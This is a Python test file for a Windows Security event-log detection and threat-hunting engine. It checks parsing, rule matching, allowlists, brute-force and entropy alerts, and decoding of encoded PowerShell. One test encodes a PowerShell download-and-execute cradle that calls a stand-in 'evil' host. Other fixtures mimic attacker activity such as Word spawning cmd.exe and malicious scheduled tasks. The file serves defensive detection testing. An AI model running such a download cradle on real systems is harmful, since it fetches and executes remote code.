from __future__ import annotations

import base64
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import yaml

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from engine import DetectionEngine, _match_modifier, decode_powershell_payload, shannon_entropy
from hunt import build_user_timeline, hunt_rare_processes, hunt_suspicious_parent_child
from parser import parse_xml_record


def _event(event_id: int, ts: datetime, **event_data):
    return {
        "event_id": event_id,
        "timestamp": ts.isoformat().replace("+00:00", "Z"),
        "computer": "TESTHOST",
        "channel": "Security",
        "record_id": 1,
        "event_data": event_data,
    }


def test_parse_xml_record_4688():
    xml = """
    <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System>
        <Provider Name="Microsoft-Windows-Security-Auditing" />
        <EventID>4688</EventID>
        <TimeCreated SystemTime="2026-01-15T12:00:00.123456Z" />
        <Computer>WORKSTATION-01</Computer>
        <Channel>Security</Channel>
        <EventRecordID>42</EventRecordID>
      </System>
      <EventData>
        <Data Name="SubjectUserName">jdoe</Data>
        <Data Name="NewProcessName">C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data>
        <Data Name="CommandLine">powershell.exe -enc AAAA</Data>
      </EventData>
    </Event>
    """
    rec = parse_xml_record(xml)
    assert rec["event_id"] == 4688
    assert rec["timestamp"] == "2026-01-15T12:00:00.123456Z"
    assert rec["computer"] == "WORKSTATION-01"
    assert rec["channel"] == "Security"
    assert rec["record_id"] == 42
    assert rec["event_data"]["SubjectUserName"] == "jdoe"
    assert rec["event_data"]["NewProcessName"].endswith("powershell.exe")
    assert rec["event_data"]["CommandLine"] == "powershell.exe -enc AAAA"


def test_parse_xml_record_4625():
    xml = """
    <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System>
        <EventID>4625</EventID>
        <TimeCreated SystemTime="2026-01-15T12:01:00.000000Z" />
        <Computer>DC01</Computer>
        <Channel>Security</Channel>
        <EventRecordID>100</EventRecordID>
      </System>
      <EventData>
        <Data Name="TargetUserName">administrator</Data>
        <Data Name="IpAddress">10.0.0.5</Data>
        <Data Name="LogonType">3</Data>
      </EventData>
    </Event>
    """
    rec = parse_xml_record(xml)
    assert rec["event_id"] == 4625
    assert rec["event_data"]["TargetUserName"] == "administrator"
    assert rec["event_data"]["IpAddress"] == "10.0.0.5"


def test_parse_xml_record_4624():
    xml = """
    <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System>
        <EventID>4624</EventID>
        <TimeCreated SystemTime="2026-01-15T12:02:00.000000Z" />
        <Computer>DC01</Computer>
        <Channel>Security</Channel>
        <EventRecordID>101</EventRecordID>
      </System>
      <EventData>
        <Data Name="TargetUserName">jdoe</Data>
        <Data Name="LogonType">10</Data>
        <Data Name="IpAddress">192.168.1.20</Data>
        <Data Name="WorkstationName">LAPTOP1</Data>
      </EventData>
    </Event>
    """
    rec = parse_xml_record(xml)
    assert rec["event_id"] == 4624
    assert rec["event_data"]["LogonType"] == "10"


def test_parse_xml_record_4698():
    xml = """
    <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System>
        <EventID>4698</EventID>
        <TimeCreated SystemTime="2026-01-15T12:03:00.000000Z" />
        <Computer>WORKSTATION-01</Computer>
        <Channel>Security</Channel>
        <EventRecordID>102</EventRecordID>
      </System>
      <EventData>
        <Data Name="SubjectUserName">jdoe</Data>
        <Data Name="TaskName">\\Updater\\BadTask</Data>
        <Data Name="TaskContent">&lt;Command&gt;powershell.exe&lt;/Command&gt;</Data>
      </EventData>
    </Event>
    """
    rec = parse_xml_record(xml)
    assert rec["event_id"] == 4698
    assert rec["event_data"]["TaskName"] == "\\Updater\\BadTask"
    assert "powershell" in rec["event_data"]["TaskContent"].lower()


def test_match_modifiers_case_insensitive():
    assert _match_modifier("C:\\Windows\\System32\\CMD.EXE", "endswith", ["\\cmd.exe"])
    assert _match_modifier("PowerShell -EncodedCommand AAA", "contains", ["-encodedcommand"])
    assert _match_modifier("SYSTEM", "equals", ["system"])
    assert _match_modifier("FooBar", "startswith", ["foo"])
    assert not _match_modifier("notepad.exe", "endswith", ["\\cmd.exe"])


def test_rule_matching_all_any_exclude(tmp_path: Path):
    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    rule = {
        "id": "test_rule",
        "title": "Test Rule",
        "severity": "high",
        "tactic": "Execution",
        "technique": "T0001",
        "event_id": 4688,
        "detection": {
            "all_of": [{"field": "Channel", "equals": ["Security"]}],
            "any_of": [
                {"field": "NewProcessName", "endswith": ["\\cmd.exe"]},
                {"field": "CommandLine", "contains": ["-enc"]},
            ],
            "exclude": [{"field": "SubjectUserName", "equals": ["SYSTEM"]}],
        },
        "summary": "hit",
        "detail": "detail",
        "user_field": "SubjectUserName",
    }
    (rules_dir / "test.yml").write_text(yaml.safe_dump(rule), encoding="utf-8")
    engine = DetectionEngine(rules_dir=rules_dir, allowlist_path=None)
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)

    # matches any_of via CommandLine and all_of channel, not excluded
    ev = _event(4688, base, SubjectUserName="jdoe", Channel="Security", NewProcessName="x.exe", CommandLine="powershell -enc AAA")
    ev["channel"] = "Security"
    alerts = engine.evaluate_event(ev)
    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "test_rule"

    # excluded
    ev2 = _event(4688, base, SubjectUserName="SYSTEM", NewProcessName="C:\\x\\cmd.exe", CommandLine="")
    alerts2 = engine.evaluate_event(ev2)
    assert alerts2 == []

    # any_of not satisfied
    ev3 = _event(4688, base, SubjectUserName="jdoe", NewProcessName="C:\\x\\notepad.exe", CommandLine="clean")
    assert engine.evaluate_event(ev3) == []


def test_allowlist_suppression(tmp_path: Path):
    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    rule = {
        "id": "proc",
        "title": "Proc",
        "severity": "low",
        "tactic": "Execution",
        "technique": "T1059",
        "event_id": 4688,
        "detection": {"any_of": [{"field": "NewProcessName", "contains": ["svchost.exe"]}]},
        "summary": "proc",
        "detail": "d",
        "user_field": "SubjectUserName",
    }
    (rules_dir / "proc.yml").write_text(yaml.safe_dump(rule), encoding="utf-8")
    allowlist = {
        "suppress": {
            "SubjectUserName": {"equals": ["SYSTEM"]},
            "NewProcessName": {"contains": ["\\Windows\\System32\\svchost.exe"]},
        }
    }
    allow_path = tmp_path / "allowlist.yml"
    allow_path.write_text(yaml.safe_dump(allowlist), encoding="utf-8")
    engine = DetectionEngine(rules_dir=rules_dir, allowlist_path=allow_path)
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)

    suppressed_by_user = _event(4688, base, SubjectUserName="SYSTEM", NewProcessName="C:\\evil\\svchost.exe")
    assert engine.is_suppressed(suppressed_by_user)
    assert engine.evaluate_event(suppressed_by_user) == []

    suppressed_by_path = _event(4688, base, SubjectUserName="jdoe", NewProcessName="C:\\Windows\\System32\\svchost.exe")
    assert engine.is_suppressed(suppressed_by_path)

    not_suppressed = _event(4688, base, SubjectUserName="jdoe", NewProcessName="C:\\Users\\jdoe\\svchost.exe")
    assert not engine.is_suppressed(not_suppressed)
    alerts = engine.evaluate_event(not_suppressed)
    assert len(alerts) == 1


def test_bruteforce_sliding_window(tmp_path: Path):
    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    rule = {
        "id": "brute_force_4625",
        "title": "Brute Force",
        "severity": "high",
        "tactic": "Credential Access",
        "technique": "T1110",
        "event_id": 4625,
        "detection": {"all_of": [{"field": "TargetUserName", "contains": [""]}]},
        "aggregation": {"type": "sliding_window", "window_seconds": 60, "threshold": 5, "group_by": "TargetUserName"},
        "summary": "Brute {TargetUserName}",
        "detail": "count={count}",
        "user_field": "TargetUserName",
    }
    (rules_dir / "bf.yml").write_text(yaml.safe_dump(rule), encoding="utf-8")
    engine = DetectionEngine(rules_dir=rules_dir, allowlist_path=None)
    base = datetime(2026, 1, 1, 12, 0, 0, tzinfo=timezone.utc)

    # 4 events within 60s -> no alert
    alerts = []
    for i in range(4):
        alerts.extend(engine.evaluate_event(_event(4625, base + timedelta(seconds=i * 10), TargetUserName="admin", IpAddress="1.2.3.4")))
    assert alerts == []

    # 5th event within 60s -> alert
    alerts = engine.evaluate_event(_event(4625, base + timedelta(seconds=40), TargetUserName="admin", IpAddress="1.2.3.4"))
    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "brute_force_4625"
    assert "count=5" in alerts[0]["detail"]

    # window expiry: events outside 60s should not count toward new burst
    engine2 = DetectionEngine(rules_dir=rules_dir, allowlist_path=None)
    # 4 events at t=0,10,20,30
    for i in range(4):
        assert engine2.evaluate_event(_event(4625, base + timedelta(seconds=i * 10), TargetUserName="admin")) == []
    # 5th at t=70 is outside 60s window relative to t=0, so oldest expires and count stays 4
    assert engine2.evaluate_event(_event(4625, base + timedelta(seconds=70), TargetUserName="admin")) == []
    # 4 more events inside a fresh window -> still no alert until 5th in-window event
    for sec in [80, 90, 100]:
        assert engine2.evaluate_event(_event(4625, base + timedelta(seconds=sec), TargetUserName="admin")) == []
    # 5th event within the current 60s window triggers alert
    res = engine2.evaluate_event(_event(4625, base + timedelta(seconds=110), TargetUserName="admin"))
    assert len(res) == 1
    assert res[0]["rule_id"] == "brute_force_4625"


def test_shannon_entropy_and_high_entropy_4688(tmp_path: Path):
    # deterministic low vs high entropy
    assert shannon_entropy("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA") < 1.0
    high = "Aq9z$K!mP2#xR7@vL4^nT8&bY1*eW6%uI3+oQ5=J0~sD"
    assert shannon_entropy(high) > 3.5

    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    engine = DetectionEngine(rules_dir=rules_dir, allowlist_path=None)
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)
    # High-entropy, long command line with no static keyword match
    noisy = "powershell.exe " + "".join([f"{i:02x}Zx$QwErTyUiOpAsDfGhJkL" for i in range(6)])
    ev = _event(
        4688,
        base,
        SubjectUserName="jdoe",
        NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        CommandLine=noisy,
    )
    alerts = engine.evaluate_event(ev)
    ent = [a for a in alerts if a["rule_id"] == "RULE-4688-ENTROPY"]
    assert ent, f"Expected entropy alert, got {alerts}"
    assert ent[0]["severity"] == "high"
    assert ent[0]["technique"] == "T1027"
    assert ent[0]["tactic"] == "Defense Evasion"


def test_base64_utf16le_decoding_on_enc_command(tmp_path: Path):
    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    # Minimal rule to ensure 4688 alert fires on -enc
    rule = {
        "id": "enc_rule",
        "title": "Enc",
        "severity": "high",
        "tactic": "Execution",
        "technique": "T1059.001",
        "event_id": 4688,
        "detection": {"any_of": [{"field": "CommandLine", "contains": ["-enc"]}]},
        "summary": "enc",
        "detail": "CommandLine={CommandLine}",
        "user_field": "SubjectUserName",
    }
    (rules_dir / "r.yml").write_text(yaml.safe_dump(rule), encoding="utf-8")
    engine = DetectionEngine(rules_dir=rules_dir, allowlist_path=None)
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://evil')"
    b64 = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    cmd = f"powershell.exe -NoP -EncodedCommand {b64}"
    ev = _event(
        4688,
        datetime(2026, 1, 1, tzinfo=timezone.utc),
        SubjectUserName="jdoe",
        NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        CommandLine=cmd,
    )
    alerts = engine.evaluate_event(ev)
    assert alerts
    assert any("Decoded:" in a["detail"] and "DownloadString" in a["detail"] for a in alerts)
    # helper also works directly
    assert "DownloadString" in (decode_powershell_payload(cmd) or "")


def test_hunt_rare_process_and_suspicious_parent_child():
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)
    events = [
        _event(4688, base, SubjectUserName="u1", NewProcessName=r"C:\Tools\rare.exe", CommandLine="rare.exe", ParentProcessName=r"C:\Windows\explorer.exe"),
        _event(4688, base + timedelta(seconds=1), SubjectUserName="u1", NewProcessName=r"C:\Tools\common.exe", CommandLine="common.exe", ParentProcessName=r"C:\Windows\explorer.exe"),
        _event(4688, base + timedelta(seconds=2), SubjectUserName="u1", NewProcessName=r"C:\Tools\common.exe", CommandLine="common.exe", ParentProcessName=r"C:\Windows\explorer.exe"),
        _event(4688, base + timedelta(seconds=3), SubjectUserName="u1", NewProcessName=r"C:\Tools\common.exe", CommandLine="common.exe", ParentProcessName=r"C:\Windows\explorer.exe"),
        _event(4688, base + timedelta(seconds=4), SubjectUserName="victim", NewProcessName=r"C:\Windows\System32\cmd.exe", CommandLine="cmd.exe /c whoami", ParentProcessName=r"C:\Program Files\Microsoft Office\WINWORD.EXE"),
    ]
    rare = hunt_rare_processes(events)
    assert any(r["process_path"].lower().endswith("rare.exe") and r["execution_count"] == 1 for r in rare)
    assert not any(r["process_path"].lower().endswith("common.exe") for r in rare)

    chains = hunt_suspicious_parent_child(events)
    assert len(chains) == 1
    assert chains[0]["child_process"].lower().endswith("cmd.exe")
    assert "winword.exe" in chains[0]["parent_process"].lower()


def test_user_timeline_reconstruction_chronological():
    base = datetime(2026, 1, 1, 12, 0, 0, tzinfo=timezone.utc)
    events = [
        _event(4688, base + timedelta(minutes=3), SubjectUserName="svc_backup", NewProcessName=r"C:\Windows\System32\powershell.exe", CommandLine="powershell -enc AAA"),
        _event(4624, base + timedelta(minutes=1), TargetUserName="svc_backup", LogonType="10", IpAddress="1.2.3.4", WorkstationName="WS"),
        _event(4625, base + timedelta(seconds=30), TargetUserName="svc_backup", LogonType="10", IpAddress="1.2.3.4", Status="0xC000006D"),
        _event(4698, base + timedelta(minutes=4), SubjectUserName="svc_backup", TaskName=r"\BadTask", TaskContent="<Command>powershell</Command>"),
        _event(4672, base + timedelta(minutes=2), SubjectUserName="svc_backup", PrivilegeList="SeDebugPrivilege"),
        _event(4624, base + timedelta(minutes=5), TargetUserName="other", LogonType="3", IpAddress="10.0.0.1", WorkstationName="X"),
    ]
    tl = build_user_timeline(events, "SVC_BACKUP")
    ids = [e["event_id"] for e in tl]
    assert ids == [4625, 4624, 4672, 4688, 4698]
    assert all("svc_backup" in (e["details"] + e["action"] + e["source"]).lower() or e["event_id"] for e in tl)
    assert build_user_timeline(events, "missing") == []
